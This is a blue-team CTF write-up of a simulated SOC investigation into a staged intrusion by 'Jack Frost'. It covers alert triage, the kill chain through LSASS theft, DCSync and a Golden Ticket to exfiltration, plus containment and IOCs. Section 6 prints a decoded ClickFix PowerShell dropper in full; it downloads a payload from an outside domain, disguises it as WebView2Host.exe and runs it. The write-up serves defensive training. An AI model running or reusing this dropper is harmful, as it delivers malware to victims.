# ColdTrail — North Pole SOC Investigation (Jack Frost Multi-Stage Intrusion)

**Category:** Blue team / SOC investigation & incident response (simulated Defender-style portal)
**Scenario:** "Something strange is happening at the North Pole. Alerts are firing, the dashboard is lighting up, and somehow information is being leaked." As a North Pole Security SOC analyst, triage the queue, pivot through the evidence, and uncover a multi-stage intrusion.
**Outcome:** Investigated and contained a full intrusion by **Jack Frost** — from phishing foothold through domain compromise to research-data exfiltration.

---

## 1. Summary

ColdTrail is a defender challenge: a simulated North Pole SOC portal (**NP-SOC**) where the work is reading alerts, device timelines, and an incident graph rather than exploiting a target. The onboarding queue looks routine, but pulling the threads reveals a **high-severity, multi-stage intrusion**.

The core analytical pivot is decoding a **malicious PowerShell `-EncodedCommand`** found in a "Suspicious PowerShell command line" alert. It unmasks a ClickFix-style dropper that reaches out to the C2 domain `frostlink-cdn.planetfrost.icu`, pulls a payload, and disguises it as `WebView2Host.exe`. From that foothold the attacker — **Jack Frost** — steals credentials from LSASS, escalates to a domain admin, performs **DCSync** to steal the `krbtgt` key, forges a **Golden Ticket**, plants a hidden persistence account, and finally exfiltrates the elves' pyramid research to an external server. Containment is blocking the exfil IP and isolating the affected hosts.

---

## 2. Challenge environment

Challenge instances are managed by **GateXOR** (a "time-shifting alligator" that builds/tears down instances; one instance per player, and explicitly *not* a hacking target):

![GateXOR instance manager building the challenge storage](images/01-gatexor-instance.png)

Entry is the **ColdTrail** portal — a simulated North Pole SOC:

![ColdTrail portal entry — North Pole Security Operations](images/02-portal-entry.png)

---

## 3. The SOC portal & sizing up the estate

The **NP-SOC** Overview dashboard is the analyst's landing page — active incidents, discovered-device inventory, and an action center:

![NP-SOC Overview: 1 active incident, 154 discovered devices](images/03-soc-overview-estate.png)

The estate at a glance (first onboarding objective — *"size up the estate"*):

- **154 total discovered devices** — 8 IoT, 141 endpoints, 32 high-value.
- By device type: **99 workstations, 42 servers, 8 IoT, 5 network devices**.
- **1 active incident:** *"Daily triage — routine activity review"* (the routine-looking queue that turns out to be the thread to pull).

Navigation is organized into **Investigation & response** and **Assets** (Devices, Identities).

---

## 4. Analyst onboarding — the guided triage

The challenge is scored through a **Challenge Objectives** panel (7 objectives in the Analyst Onboarding track, 25 pts each). These teach the portal while walking the evidence:

![Challenge Objectives — Analyst Onboarding track](images/04-analyst-objectives.png)

| # | Objective | What it asks | Evidence / answer |
|---|---|---|---|
| 1 | Size up the estate | Read the dashboard | **154 devices** (completed, +25) |
| 2 | Locate the domain controller | Find primary DC `np-dc-01`, report its private IP | DC is `np-dc-01`; IP `10.10.2.10` appears entered in the panel |
| 3 | Walk the device timeline | Open `np-it-01` Timeline, find the PsExec (lateral-movement) activity, report its MITRE technique ID | PsExec lateral movement (see note below) |
| 4 | Filter the alert queue | Filter Alerts to **Medium** severity; of the two Medium alerts, open the suspicious-PowerShell one and name the `.ps1` executed | `.ps1` name not captured in the provided screenshots |
| 5 | Read the alert evidence | In the "Suspicious PowerShell command line" alert, report the user account that ran the script | Not explicitly captured (see §7 for the phished elf `wopenslae`) |
| 6–7 | (further onboarding) | Continue triage into the correlated incident | Leads into the high-severity incident (§5–§7) |

> **MITRE note (objective 3):** PsExec-driven lateral movement is most commonly mapped to **T1021.002 — Remote Services: SMB/Windows Admin Shares**, with related mappings **T1570 (Lateral Tool Transfer)** and **T1569.002 (System Services: Service Execution)**. The exact ID the challenge accepts isn't visible in the provided screenshots, so confirm against the portal's Timeline detail.

---

## 5. The incident — attack story & graph

Completing onboarding correlates the alerts into a single **high-severity, multi-stage intrusion**. The incident view (ID 1, *Daily triage — routine activity review*) exposes the **Attack story**, the **alert list**, and an **incident graph** linking processes, hosts, identities, and network indicators:

![Incident attack story and graph, with a high-severity incident notification](images/05-incident-attack-story.png)

The correlated alerts chain together:

- **A newly-seen signed application was executed**
- **Connection to a low-reputation domain**
- **Suspicious PowerShell command line**
- **Use of a known lateral-movement tool (PsExec)**

The graph ties together processes (`powershell.exe`, `msedge.exe`, `NPSOC-VPN-Setup.exe`), hosts (`np-it-01`, `np-wks-hr01`), identities (`pminstix`, `asnowball`), and network indicators (`104.18.32.77`, `holiday-ecards.nor…`). A notification confirms: *"Defender just correlated a high-severity, multi-stage intrusion."*

---

## 6. Key pivot — decoding the malicious PowerShell

The central technical step is decoding the Base64 **PowerShell `-EncodedCommand`** flagged by the suspicious-PowerShell alert. The giveaway that it's `-EncodedCommand` is that it's Base64 of **UTF-16LE** text (an `A` between most characters). Decoded, it's a **ClickFix-style dropper**:

![Decoding the PowerShell -EncodedCommand payload](images/06-powershell-decode.png)

```powershell
$ProgressPreference='SilentlyContinue';
$h=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('ZnJvc3RsaW5rLWNkbi5wbGFuZXRmcm9zdC5pY3U='));
curl "https://$h/cdn/v2/blob" -OutFile $env:public/blob;
sleep 10;
move $env:public/blob $env:public/WebView2Host.exe;
start $env:public/WebView2Host.exe;
$a = "\\45.94.31.176\a"   # I am not a robot - Verification ID: a1b2c3
```

What it does, step by step:

1. **Silences progress output** (`$ProgressPreference='SilentlyContinue'`) so nothing flashes on screen.
2. **Hides the download host behind a second Base64 layer** — `ZnJvc3RsaW5rLWNkbi5wbGFuZXRmcm9zdC5pY3U=` decodes to **`frostlink-cdn.planetfrost.icu`**.
3. **Downloads a payload** from `https://frostlink-cdn.planetfrost.icu/cdn/v2/blob` into the Public folder as `blob`.
4. **Waits 10 seconds, then renames it `WebView2Host.exe`** — masquerading as a legitimate Microsoft Edge WebView2 component (LOLBin-style disguise in the process list).
5. **Runs it** (`start …WebView2Host.exe`).
6. The trailing `$a = "\\45.94.31.176\a"` references a **UNC path to `45.94.31.176`**, and the lure marker `# I am not a robot - Verification ID: a1b2c3` confirms the **ClickFix / fake-CAPTCHA** social-engineering technique.

> Treat this as **live/hostile infrastructure** — analyze only; never execute the command or fetch from the hosts.

---

## 7. Full attack chain — Jack Frost's trail

Resolving the incident reveals the complete narrative. The culprit is **Jack Frost**, whose goal was to quietly spy on the elves and copy their secret North Pole pyramid research:

![Incident Resolved — the full Jack Frost kill chain](images/07-incident-resolved-summary.png)

Mapped to the intrusion lifecycle (ATT&CK tactics in brackets):

1. **Initial access [Phishing]** — a fake "prove you're human" message to the elf **`wopenslae`**; pasting the command onto **`np-wks-pz`** launched the hidden **`WebView2Host.exe`**, which called home to **`frostlink-cdn.planetfrost.icu`**.
2. **Credential theft [Credential Access]** — the implant read **`lsass.exe`** and copied elf credentials.
3. **Privilege escalation [Privilege Escalation]** — mapped the admins, chose **`adm-evergreen`**, and abused the certificate system to impersonate that admin.
4. **Domain compromise & persistence [Credential Access / Persistence]** — used **DCSync** to copy the **`krbtgt`** key, forged a **Golden Ticket** (all-access), and hid a spare account **`svc-telemetry`** for later re-entry.
5. **Exfiltration [Exfiltration]** — reached the research host **`np-research-01`**, zipped the pyramid research, and used a **scheduled task** to upload it to **`185.143.223.47`**.

---

## 8. Containment — how it was stopped

- **Blocked `185.143.223.47`** — cut off Jack Frost's exfiltration/C2 server, stopping further commands and data theft.
- **Isolated `np-wks-pz`** — removed the attacker's first foothold so he couldn't spread.
- **Isolated `np-research-01`** — protected the research host and the pyramid data.

Follow-on hardening implied by the chain: reset `krbtgt` (twice) to invalidate the Golden Ticket, remove the `svc-telemetry` persistence account, rotate `adm-evergreen` and any LSASS-exposed credentials, and revoke/reissue the abused certificates.

---

## 9. Indicators of compromise (IOCs)

| Type | Indicator | Role |
|---|---|---|
| C2 domain | `frostlink-cdn.planetfrost.icu` | Dropper download host (Base64-hidden) |
| Payload URL | `https://frostlink-cdn.planetfrost.icu/cdn/v2/blob` | Second-stage download |
| Dropped file | `%public%\WebView2Host.exe` | Payload masquerading as Edge WebView2 |
| IP (UNC) | `45.94.31.176` | Secondary/UNC host in the lure command |
| Exfil/C2 IP | `185.143.223.47` | Scheduled-task upload destination |
| Lure marker | `# I am not a robot - Verification ID: a1b2c3` | ClickFix / fake-CAPTCHA tell |
| First foothold host | `np-wks-pz` | Elf `wopenslae`'s workstation |
| Research host | `np-research-01` | Exfiltration source |
| Compromised accounts | `wopenslae`, `adm-evergreen`, `krbtgt`, `svc-telemetry` (planted) | Phished / escalated / forged / persistence |

---

## 10. Key takeaways

- **ClickFix / fake-CAPTCHA phishing is the entry point.** A user pasting a "prove you're human" command into PowerShell is the whole foothold — user-awareness training and blocking clipboard-driven `-EncodedCommand` execution matter most here.
- **Decode `-EncodedCommand`, then decode again.** The payload nests Base64 (UTF-16LE outer, then a Base64 string literal for the C2 domain) specifically to defeat shallow log review. Always peel every layer.
- **Masquerading as `WebView2Host.exe`** is a LOLBin-style disguise — process name alone isn't trust; verify path (`%public%`), signature, and parent process.
- **Follow the kill chain to the crown jewels.** The alerts looked routine, but the thread led through LSASS theft → cert-based privilege escalation → DCSync/Golden Ticket → scheduled-task exfiltration. DCSync and `krbtgt` theft mean the whole domain is compromised; containment must include a `krbtgt` double-reset, not just host isolation.
- **Containment = cut C2 + isolate endpoints**, but eradication must also remove persistence (`svc-telemetry`) and invalidate forged Kerberos tickets.

---
